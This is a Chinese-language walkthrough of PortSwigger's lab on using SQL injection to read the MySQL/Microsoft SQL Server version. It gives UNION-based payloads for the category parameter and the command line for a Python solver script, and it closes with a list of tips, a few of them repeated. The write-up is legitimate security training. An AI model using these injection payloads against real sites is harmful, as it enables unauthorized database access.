# PortSwigger SQL Injection Lab 4 - MySQL / Microsoft 数据库版本查询

## 1. 靶场信息

平台：PortSwigger Web Security Academy
模块：SQL Injection
关卡：SQL injection attack, querying the database type and version on MySQL and Microsoft
难度：PRACTITIONER
目标：利用 SQL 注入查询 MySQL 或 Microsoft SQL Server 的版本字符串，并让它显示在网页上。

## 2. 漏洞原理

商品分类筛选参数 category 存在 SQL 注入。后台查询推测为：

SELECT ... FROM products WHERE category = '用户输入'

该关卡使用 MySQL 或 Microsoft SQL Server，版本查询语法是：

SELECT @@version

因此需要先判断原查询有几列，再找到哪一列会回显到页面，最后用 UNION SELECT @@version 把版本信息显示到页面上。

## 3. 手工验证过程

### 第一步：判断列数

在 Burp Suite 的 Params 面板中，将 category 参数改为：

当前分类名' order by 2-- -

页面正常显示，说明至少有 2 列。

再改为：

当前分类名' order by 3-- -

页面返回 500 Internal Server Error，说明第 3 列不存在，原查询共 2 列。

### 第二步：找回显位

将 category 改为：

当前分类名' union select 'a','b'-- -

页面回显 a 和 b，说明两列都可以作为回显位。

### 第三步：查询数据库版本

将 category 改为：

当前分类名' union select @@version,null-- -

或：

当前分类名' union select null,@@version-- -

页面显示 MySQL 版本字符串（例如 8.0.42-0ubuntu0.20.04.1），靶场右上角变为绿色 Solved。

<img width="2560" height="1600" alt="lab4_web_solved" src="https://github.com/user-attachments/assets/12e90b2e-b23b-47e6-b086-674ddf6e3a7b" />


## 4. Python 自动化脚本验证

脚本位置：

Security-Scripts/SQLi/sqli-lab-04.py

运行命令：

python sqli-lab-04.py "https://<YOUR-LAB-ID>.web-security-academy.net" "Gifts' union select @@version,null-- -"

终端输出：

[*] 状态码: 200
[+]SQL注入成功！成功获取数据库版本。

<img width="2560" height="1600" alt="lab4_python_success" src="https://github.com/user-attachments/assets/186557b2-b317-4134-bbdf-ee12df52506a" />


## 5. 关键知识点与踩坑总结

MySQL 和 Microsoft SQL Server 的版本查询语句是 SELECT @@version。
Oracle 版本查询是 SELECT banner FROM v$version，需要 FROM dual。
UNION SELECT 列数必须和原查询一致。
当前实例的分类名必须从页面或 Burp 请求里确认，不能直接套用上一关。
末尾注释符 -- 后要有空格保护，建议写 -- -。
脚本拼 URL 时 /filter 前必须有斜杠，否则会请求到错误路径。
PowerShell 传 payload 时 $version 可能被当成变量展开；本关是 @@version，不受影响，但仍建议用双引号完整包住 payload。
脚本不能只判断 MySQL 或 @@version，因为可能题目提示区本身就有，必须判断状态码 200、排除错误页，并确认商品区出现版本字符串或页面 is-solved。
脚本拼 URL 时 /filter 前必须有斜杠，否则会请求到错误路径。
PowerShell 传 payload 时 $version 可能被当成变量展开；本关是 @@version，不受影响，但仍建议用双引号完整包住 payload。
脚本不能只判断 MySQL 或 @@version，因为题目提示区本身就有，必须判断状态码 200、排除错误页，并确认商品区出现版本字符串或页面 is-solved。
